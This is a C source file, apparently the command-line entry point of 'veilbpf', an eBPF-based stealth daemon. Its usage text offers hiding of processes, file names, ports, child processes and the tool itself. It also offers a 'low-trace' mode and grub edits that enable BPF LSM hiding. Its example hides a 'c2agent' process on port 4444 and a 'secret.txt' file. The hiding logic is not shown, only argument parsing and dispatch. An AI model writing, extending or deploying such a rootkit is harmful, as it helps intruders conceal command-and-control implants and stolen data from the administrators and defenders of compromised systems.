#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdbool.h>

#include "veilbpf.h"

static void usage(FILE *f)
{
	fprintf(f,
"veilbpf %s - visibility control daemon (x86_64 Linux)\n"
"\n"
"Usage: veilbpf <command> [options]\n"
"\n"
"Commands:\n"
"  run [options]        low-trace parameterized mode: no config file, no\n"
"                       systemd/grub changes, no pins by default\n"
"                       e.g. veilbpf run --comm c2agent --port 4444 --name secret.txt -d\n"
"                       (see: veilbpf run --help)\n"
"  daemon [-c FILE] [--force-legacy] [--no-lsm] [--no-pin] [-v]\n"
"                       run in foreground from a config file\n"
"                       --force-legacy: force the fully-inlined, pre-5.10\n"
"                       compatible BPF build; --no-lsm: skip LSM companion;\n"
"                       --no-pin: do not pin links/maps to bpffs\n"
"  stop [--pidfile FILE]  stop a running daemon and remove pinned state\n"
"  status [-c FILE] [--pidfile FILE]\n"
"                       show daemon/pin/config/stats summary\n"
"  doctor [-v]          print kernel capability report\n"
"  install [--config FILE]\n"
"                       install binary, config, systemd service and start\n"
"  uninstall [--purge] [--restore-grub]\n"
"                       stop, remove service/binary (and config/grub)\n"
"  lsm-enable           add bpf to the boot lsm= list (grub) for direct-path hiding\n"
"  lsm-disable          restore grub config backed up by lsm-enable\n"
"  version | help\n"
"\n"
"Config keys (see %s):\n"
"  hide_pid, hide_comm, hide_name, hide_port, hide_children, hide_self, pin, pin_dir\n",
		VEILBPF_VERSION, VEILBPF_CONF_DEFAULT);
}

int main(int argc, char **argv)
{
	const char *cmd;
	const char *conf = VEILBPF_CONF_DEFAULT;
	bool force_legacy = false, no_lsm = false, no_pin = false, verbose = false;
	bool purge = false, restore_grub = false;
	const char *conf_src = NULL;

	if (argc < 2) {
		usage(stderr);
		return 2;
	}
	cmd = argv[1];
	if (!strcmp(cmd, "version") || !strcmp(cmd, "--version")) {
		printf("veilbpf %s\n", VEILBPF_VERSION);
		return 0;
	}
	if (!strcmp(cmd, "help") || !strcmp(cmd, "--help") || !strcmp(cmd, "-h")) {
		usage(stdout);
		return 0;
	}
	if (!strcmp(cmd, "run") || !strcmp(cmd, "quick"))
		return cmd_run(argc, argv);
	if (!strcmp(cmd, "daemon")) {
		for (int i = 2; i < argc; i++) {
			if (!strcmp(argv[i], "-c") || !strcmp(argv[i], "--config")) {
				if (++i >= argc) {
					fprintf(stderr, "veilbpf: -c needs an argument\n");
					return 2;
				}
				conf = argv[i];
			} else if (!strcmp(argv[i], "--force-legacy")) {
				force_legacy = true;
			} else if (!strcmp(argv[i], "--no-lsm")) {
				no_lsm = true;
			} else if (!strcmp(argv[i], "--no-pin")) {
				no_pin = true;
			} else if (!strcmp(argv[i], "-v") || !strcmp(argv[i], "--verbose")) {
				verbose = true;
			} else {
				fprintf(stderr, "veilbpf: unknown daemon option %s\n", argv[i]);
				return 2;
			}
		}
		return cmd_daemon(conf, force_legacy, no_lsm, no_pin, verbose);
	}
	if (!strcmp(cmd, "stop")) {
		const char *pidfile = NULL;

		for (int i = 2; i < argc; i++) {
			if (!strcmp(argv[i], "--pidfile") && i + 1 < argc)
				pidfile = argv[++i];
			else {
				fprintf(stderr, "veilbpf: unknown stop option %s\n", argv[i]);
				return 2;
			}
		}
		return cmd_stop(pidfile);
	}
	if (!strcmp(cmd, "status")) {
		const char *pidfile = NULL;

		for (int i = 2; i < argc; i++) {
			if ((!strcmp(argv[i], "-c") || !strcmp(argv[i], "--config")) && i + 1 < argc)
				conf = argv[++i];
			else if (!strcmp(argv[i], "--pidfile") && i + 1 < argc)
				pidfile = argv[++i];
			else {
				fprintf(stderr, "veilbpf: unknown status option %s\n", argv[i]);
				return 2;
			}
		}
		return cmd_status(conf, pidfile);
	}
	if (!strcmp(cmd, "doctor"))
		return cmd_doctor(argc > 2 && !strcmp(argv[2], "-v"));
	if (!strcmp(cmd, "install")) {
		for (int i = 2; i < argc; i++) {
			if (!strcmp(argv[i], "--config") && i + 1 < argc)
				conf_src = argv[++i];
			else {
				fprintf(stderr, "veilbpf: unknown install option %s\n", argv[i]);
				return 2;
			}
		}
		return cmd_install(conf_src);
	}
	if (!strcmp(cmd, "uninstall")) {
		for (int i = 2; i < argc; i++) {
			if (!strcmp(argv[i], "--purge"))
				purge = true;
			else if (!strcmp(argv[i], "--restore-grub"))
				restore_grub = true;
			else {
				fprintf(stderr, "veilbpf: unknown uninstall option %s\n", argv[i]);
				return 2;
			}
		}
		return cmd_uninstall(purge, restore_grub);
	}
	if (!strcmp(cmd, "lsm-enable"))
		return cmd_lsm_enable(false);
	if (!strcmp(cmd, "lsm-disable"))
		return cmd_lsm_enable(true);

	fprintf(stderr, "veilbpf: unknown command '%s'\n\n", cmd);
	usage(stderr);
	return 2;
}
